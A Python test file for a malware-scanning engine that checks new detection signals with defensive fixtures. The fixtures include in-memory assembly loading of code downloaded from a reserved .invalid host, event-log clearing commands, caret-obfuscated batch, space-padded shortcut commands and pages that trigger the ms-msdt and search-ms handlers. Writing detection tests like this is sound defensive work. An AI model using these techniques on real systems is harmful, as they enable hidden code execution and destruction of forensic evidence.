# SPDX-License-Identifier: GPL-3.0-or-later
# Copyright (C) 2026 Riza Karlsen
"""Signals added after the detection-gap review. Each has a harmless fixture that triggers it and an everyday
near-miss that must not. The fixtures are text written by the test; nothing is run and no address is contacted
(every host is under the reserved .invalid name)."""
import unittest

from tests import _env
import engine as E

MEMORY = 'loads a program straight into memory'
LOGS = 'clears Windows event logs'
CARETS = 'caret-split commands'
PADDED = 'shortcut command padded'
HANDLER = 'web page opens a Windows tool'


def reasons(r):
    return ' | '.join(t for _, t, _ in r['reasons'])


def script(text, name='a.ps1'):
    r = E.new_result(name)
    E.analyze_script_text(r, text.lower())
    return reasons(r)


def web(text, name='a.html'):
    r = E.new_result(name)
    E.analyze_web(r, text.encode(), name)
    return reasons(r)


def lnk(target, args):
    raw = b'L\x00\x00\x00\x01\x14\x02\x00' + b'\x00' * 68 + target.encode('utf-16-le') + b'\x00\x00' + args.encode('utf-16-le')
    r = E.new_result('a.lnk')
    E.analyze_lnk(r, raw)
    return reasons(r)


class Added(unittest.TestCase):
    def test_program_loaded_into_memory(self):
        for t in ('[System.Reflection.Assembly]::Load([Convert]::FromBase64String($b)).EntryPoint.Invoke($null, $null)',
                  '$a = [Reflection.Assembly]::Load($bytes)',
                  '[Reflection.Assembly]::Load((New-Object Net.WebClient).DownloadData("http://example.invalid/a"))',
                  '[reflection.assembly]::load([IO.File]::ReadAllBytes($p))'):
            self.assertIn(MEMORY, script(t), t)
        for t in ('[Reflection.Assembly]::LoadWithPartialName("System.Windows.Forms") | Out-Null',
                  '[System.Reflection.Assembly]::Load("System.Drawing, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b03f5f7f11d50a3a")',
                  'Add-Type -AssemblyName PresentationFramework',
                  '[Reflection.Assembly]::LoadFrom("C:\\Program Files\\App\\lib.dll")'):
            self.assertNotIn(MEMORY, script(t), t)

    def test_event_logs_cleared(self):
        for t in ('wevtutil cl Security', 'wevtutil.exe clear-log System', 'Clear-EventLog -LogName Application, System',
                  'Get-EventLog -List | ForEach-Object { $_.Clear() }; (Get-WmiObject Win32_NTEventlogFile).ClearLog()'):
            self.assertIn(LOGS, script(t), t)
        for t in ('wevtutil qe System /c:5 /rd:true /f:text', 'Get-EventLog -LogName System -EntryType Error -Newest 50',
                  'wevtutil epl Application C:\\Logs\\app.evtx', 'Write-EventLog -LogName Application -Source Backup -EventId 1 -Message done'):
            self.assertNotIn(LOGS, script(t), t)

    def test_caret_split_commands(self):
        bad = '@echo off\r\np^o^w^e^r^s^h^e^l^l -n^o^p -c "w^r^i^t^e-host hi"\r\n'
        self.assertIn(CARETS, script(bad, 'run.bat'))
        ok = ('@echo off\r\nrem carets used the ordinary way\r\necho Tom ^& Jerry\r\necho a ^| b ^> c\r\n'
              'copy "%SRC%\\*.txt" ^\r\n     "%DST%" ^\r\n     /Y\r\nset /a x=2^3\r\n')
        self.assertNotIn(CARETS, script(ok, 'build.bat'))
        # the same letters in JavaScript are XOR arithmetic, not cmd.exe
        self.assertNotIn(CARETS, script('var h=a^b^c^d; var k=e^f^g; var z=x^y^w; var q=m^n^o;', 'hash.js'))

    def test_shortcut_padded_with_spaces(self):
        cmd = r'C:\Windows\System32\cmd.exe'
        self.assertIn(PADDED, lnk(cmd, '/c "notes.txt"' + ' ' * 260 + '& echo this part is out of view'))
        self.assertNotIn(PADDED, lnk(r'C:\Program Files\Google\Chrome\Application\chrome.exe', '--profile-directory="Profile 1"  --new-window'))

    def test_page_that_opens_a_windows_protocol_handler(self):
        for t in ('<script>location.href = "ms-msdt:/id PCWDiagnostic /skip force /param x";</script>',
                  '<a href="search-ms:query=invoice&crumb=location:\\\\example.invalid\\share&displayname=Documents">Open</a>',
                  "<script>window.open('ms-officecmd:%7B%22id%22:3%7D')</script>",
                  '<meta http-equiv="refresh" content="0; url=search-ms:query=a&crumb=location:\\\\example.invalid\\s">'):
            self.assertIn(HANDLER, web(t), t)
        for t in ('<a href="ms-settings:display">Open display settings</a>',
                  '<p>Attackers have abused the search-ms: and ms-msdt: handlers; keep Windows updated.</p>',
                  '<a href="mailto:help@example.org">Mail us</a> <a href="https://example.org/search-ms-guide">guide</a>'):
            self.assertNotIn(HANDLER, web(t), t)

    def test_new_signals_alone_do_not_reach_medium_but_combine(self):
        r = E.new_result('a.ps1')
        E.analyze_script_text(r, 'clear-eventlog -logname system')
        E.finalize(r)
        self.assertEqual(r['level'], 'low')
        r = E.new_result('a.ps1')
        E.analyze_script_text(r, '$b=(new-object net.webclient).downloaddata("http://example.invalid/a")\n'
                                 '[reflection.assembly]::load($b)\nwevtutil cl security\n')
        E.finalize(r)
        self.assertIn(r['level'], ('medium', 'high', 'critical'))

    def test_existing_rule_positions_did_not_move(self):
        self.assertIn('ClickFix', E.SCRIPT_RULES[12][1])
        self.assertIs(E.CLICKFIX_RULE, E.SCRIPT_RULES[12][2])


if __name__ == '__main__':
    unittest.main()
